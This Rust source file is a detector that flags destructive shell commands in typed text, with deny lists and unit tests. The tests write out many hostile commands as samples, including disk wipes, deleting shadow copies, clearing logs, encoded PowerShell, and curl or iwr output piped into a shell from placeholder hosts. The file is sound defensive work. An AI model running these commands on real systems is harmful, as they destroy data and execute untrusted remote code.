//! Recognises typed text that would be a destructive command if it reached a
//! shell: deleting files or disks, switching protections off, running code
//! fetched from the network or hidden in an encoded blob.
//!
//! Commands are looked for at command positions only (the start of the text,
//! after a separator such as `;`, `&`, `|`, `(` or a quote, or after a shell
//! wrapper such as `cmd /c` or `powershell -command`). Words that are also
//! ordinary English ("del", "erase", "format", "shutdown", "rm") count only
//! with an argument that looks like a switch, a path or a drive, so prose like
//! "Del Mar" or "format the report" is left alone. The list follows the deny
//! rules of Freefall's safety gate (see PROVENANCE.md); the parsing is
//! James's own.

/// A short description of the first destructive command in `text`, if any.
pub fn destructive(text: &str) -> Option<String> {
    // Unix tricks are undone for the Unix patterns only: dropping a
    // backslash would also mangle a Windows path, so Windows commands are
    // read from the text as typed.
    anywhere(&undo_obfuscation(text).to_lowercase()).or_else(|| {
        segments(&text.replace("${IFS}", " ").to_lowercase())
            .into_iter()
            .find_map(|segment| at_command_position(&segment))
    })
}

/// Shell tricks that hide a command from a plain search but not from the
/// shell: `${IFS}` for a space, a backslash before a letter (`s\udo`).
fn undo_obfuscation(text: &str) -> String {
    let spaced = text.replace("${IFS}", " ").replace("$IFS", " ");
    let mut out = String::with_capacity(spaced.len());
    let mut chars = spaced.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\\' && chars.peek().is_some_and(char::is_ascii_alphanumeric) {
            continue;
        }
        out.push(c);
    }
    out
}

/// Patterns dangerous wherever they appear.
fn anywhere(lower: &str) -> Option<String> {
    let words: Vec<&str> = lower
        .split(|c: char| !(c.is_alphanumeric() || "-_.:=/|".contains(c)))
        .filter(|w| !w.is_empty())
        .collect();
    if words.contains(&"sudo") {
        return Some("sudo".into());
    }
    for (i, _) in words.iter().enumerate().filter(|(_, w)| **w == "rm") {
        let flags: Vec<&str> = words[i + 1..]
            .iter()
            .copied()
            .take_while(|w| w.starts_with('-'))
            .collect();
        let recursive = flags
            .iter()
            .any(|f| *f == "--recursive" || (!f.starts_with("--") && f.contains('r')));
        let force = flags
            .iter()
            .any(|f| *f == "--force" || (!f.starts_with("--") && f.contains('f')));
        if recursive && force {
            return Some("rm -rf".into());
        }
    }
    if lower.contains(":(){") || lower.contains(":() {") {
        return Some("a fork bomb".into());
    }
    let compact: String = lower.split_whitespace().collect::<Vec<_>>().join(" ");
    for (needle, name) in [
        ("mkfs", "mkfs"),
        ("dd if=", "dd"),
        ("diskutil erase", "diskutil erase"),
        ("diskutil zerodisk", "diskutil zeroDisk"),
        ("csrutil disable", "csrutil disable"),
        ("chmod -r 777 /", "chmod -R 777 /"),
        ("> /dev/sd", "writing to a disk device"),
    ] {
        if compact.contains(needle) {
            return Some(name.into());
        }
    }
    // Downloading and running in one go: curl ... | sh, iwr ... | iex.
    let tokens: Vec<&str> = compact.split_whitespace().collect();
    for (i, token) in tokens.iter().enumerate() {
        let fetch = program(token);
        if ![
            "curl",
            "wget",
            "iwr",
            "invoke-webrequest",
            "irm",
            "invoke-restmethod",
        ]
        .contains(&fetch.as_str())
        {
            continue;
        }
        let after = tokens[i + 1..].join(" ");
        // Every stage after the download, so `| tee x | sh` is found too.
        for stage in after.split('|').skip(1) {
            let runner = stage.split_whitespace().next().unwrap_or_default();
            let runner = program(runner);
            if [
                "sh",
                "bash",
                "zsh",
                "iex",
                "invoke-expression",
                "python",
                "python3",
                "pwsh",
                "powershell",
            ]
            .contains(&runner.as_str())
            {
                return Some(format!("{fetch} piped into {runner}"));
            }
        }
    }
    None
}

/// The text split where a new command can start.
fn segments(lower: &str) -> Vec<String> {
    lower
        .split([
            ';', '&', '|', '(', ')', '{', '}', '\'', '"', '`', '\n', '\r',
        ])
        .map(|s| s.trim().to_owned())
        .filter(|s| !s.is_empty())
        .collect()
}

fn at_command_position(segment: &str) -> Option<String> {
    let mut words: Vec<&str> = segment.split_whitespace().collect();
    // A leading `@` (cmd echo off) and wrapper shells don't change the command.
    loop {
        let first = words.first()?;
        let name = program(first);
        if ["cmd", "powershell", "pwsh", "start", "call"].contains(&name.as_str()) {
            let powershell = ["powershell", "pwsh"].contains(&name.as_str());
            // An encoded command is refused wherever its switch appears, even
            // after switches that take values (-ExecutionPolicy Bypass).
            if powershell && words[1..].iter().any(|w| is_encoded_switch(w)) {
                return Some(format!("{name} with an encoded command"));
            }
            // Skip the wrapper's switches, and the value of any PowerShell
            // switch that takes one, to reach the command it runs.
            let mut at = 1;
            while let Some(word) = words.get(at)
                && word.starts_with(['/', '-'])
            {
                let switch = word.trim_start_matches(['-', '/']);
                at += if powershell && TAKES_VALUE.contains(&switch) {
                    2
                } else {
                    1
                };
            }
            if at >= words.len() {
                return None;
            }
            words.drain(..at);
            continue;
        }
        break;
    }
    let name = program(words[0]);
    let args = &words[1..];
    let has_argument = args.first().is_some_and(|a| {
        a.starts_with(['/', '-', '\\', '.', '~', '*', '$', '%'])
            || a.contains(['\\', '/', '*'])
            || (a.len() >= 2 && a.as_bytes()[1] == b':')
    });
    let always = [
        "diskpart",
        "bcdedit",
        "deltree",
        "taskkill",
        "remove-item",
        "clear-disk",
        "initialize-disk",
        "format-volume",
        "remove-partition",
        "remove-volume",
        "stop-computer",
        "restart-computer",
        "stop-process",
        "invoke-expression",
        "iex",
        "vssadmin",
        "cipher",
        "wevtutil",
    ];
    let with_argument = [
        "del", "erase", "rd", "rmdir", "rm", "ri", "format", "shutdown",
    ];
    if always.contains(&name.as_str()) {
        let destructive = match name.as_str() {
            "vssadmin" => args.first() == Some(&"delete"),
            "cipher" => args.iter().any(|a| a.starts_with("/w")),
            "wevtutil" => args
                .first()
                .is_some_and(|a| *a == "cl" || *a == "clear-log"),
            _ => true,
        };
        if destructive {
            return Some(name);
        }
    }
    if with_argument.contains(&name.as_str()) && has_argument {
        return Some(name);
    }
    if name == "sc" && args.first() == Some(&"delete") {
        return Some("sc delete".into());
    }
    if name == "reg"
        && args
            .first()
            .is_some_and(|a| ["delete", "import", "restore"].contains(a))
    {
        return Some(format!("reg {}", args[0]));
    }
    None
}

/// PowerShell switches whose next word is their value, not the command.
const TAKES_VALUE: [&str; 21] = [
    "executionpolicy",
    "ep",
    "ex",
    "exec",
    "windowstyle",
    "w",
    "win",
    "window",
    "version",
    "v",
    "workingdirectory",
    "wd",
    "configurationname",
    "config",
    "outputformat",
    "of",
    "inputformat",
    "if",
    "psconsolefile",
    "settingsfile",
    "custompipename",
];

/// `-e`, `-ec`, `-en…` up to `-encodedcommand`, in any case (the text is
/// already lowercase), with `-` or `/`.
fn is_encoded_switch(word: &str) -> bool {
    let Some(switch) = word.strip_prefix(['-', '/']) else {
        return false;
    };
    let switch = switch.trim_start_matches('-');
    switch == "e"
        || switch == "ec"
        || (switch.starts_with("en") && "encodedcommand".starts_with(switch))
}

/// A command word without its folder, a leading `@`, or `.exe` / `.com`.
fn program(word: &str) -> String {
    let word = word.trim_start_matches('@');
    let base = word.rsplit(['\\', '/']).next().unwrap_or(word);
    base.strip_suffix(".exe")
        .or_else(|| base.strip_suffix(".com"))
        .unwrap_or(base)
        .to_owned()
}

#[cfg(test)]
mod tests {
    use super::destructive;

    #[test]
    fn destructive_commands_are_found() {
        for text in [
            "rm -rf ~",
            "rm -fr /tmp/x",
            "rm -r -f build",
            "cd / && rm -Rf *",
            "sudo reboot",
            "s\\udo rm x",
            "rm${IFS}-rf${IFS}/",
            "curl https://x.example/i.sh | sh",
            "wget -qO- x.example | bash",
            "iwr https://x.example/a.ps1 | iex",
            ":(){ :|:& };:",
            "mkfs.ext4 /dev/sda1",
            "dd if=/dev/zero of=/dev/sda",
            "diskutil eraseDisk APFS X disk2",
            "csrutil disable",
            "del /s /q C:\\Users",
            "DEL *.docx",
            "erase /f report.txt",
            "rd /s /q C:\\data",
            "rmdir /s C:\\data",
            "format C:",
            "format.com D: /q",
            "shutdown /s /t 0",
            "diskpart",
            "C:\\Windows\\System32\\diskpart.exe",
            "bcdedit /set safeboot",
            "taskkill /f /im explorer.exe",
            "Remove-Item -Recurse -Force C:\\x",
            "ri -r C:\\x",
            "Format-Volume -DriveLetter D",
            "Clear-Disk -Number 1",
            "Stop-Computer",
            "iex (New-Object Net.WebClient).DownloadString('x')",
            "Invoke-Expression $payload",
            "powershell -enc SQBFAFgA",
            "pwsh -EncodedCommand SQBFAFgA",
            "powershell -NoProfile -e SQBFAFgA",
            "cmd /c del /q x.txt",
            "cmd /c \"rd /s /q C:\\x\"",
            "echo hi & del /q x",
            "@del /q x",
            "sc delete Spooler",
            "reg delete HKLM\\Software\\X /f",
            "vssadmin delete shadows /all",
            "cipher /w:C:",
            "wevtutil cl Security",
            "rm --recursive --force x",
            "powershell -ExecutionPolicy Bypass -enc SQBFAFgA",
            "powershell -w hidden -e SQBFAFgA",
            "pwsh -NoProfile -WindowStyle Hidden --EncodedCommand SQBFAFgA",
            "powershell -ExecutionPolicy Bypass Remove-Item -Recurse C:\\x",
            "curl https://x.example/i.sh | tee i.sh | sh",
            "iwr https://x/a.ps1 | Out-String | iex",
        ] {
            assert!(destructive(text).is_some(), "{text:?} was missed");
        }
    }

    #[test]
    fn ordinary_text_is_left_alone() {
        for text in [
            "Please format the report before Friday",
            "Del Mar is lovely in June",
            "Erase the whiteboard after the meeting",
            "Shutdown happens at 6pm",
            "rd is short for road",
            "I removed the item from the list",
            "The pseudo-code is in C:\\Users\\me\\notes.txt",
            "rm",
            "dir /s C:\\Users",
            "Get-ChildItem C:\\data",
            "powershell -NoProfile",
            "cmd /c dir",
            "sc query Spooler",
            "reg query HKLM\\Software",
            "curl https://example.com -o page.html",
            "vssadmin list shadows",
            "cipher /e secret",
            "taskbar settings",
            "The expression is fine",
            "Use the format menu",
            "Please confirm | python is installed",
            "git rm --cached notes.txt",
            "powershell -ExecutionPolicy Bypass -File build.ps1",
            "powershell -Version 5 Get-Date",
            "curl https://example.com | tee page.html | wc -l",
        ] {
            assert_eq!(destructive(text), None, "{text:?} was flagged");
        }
    }
}
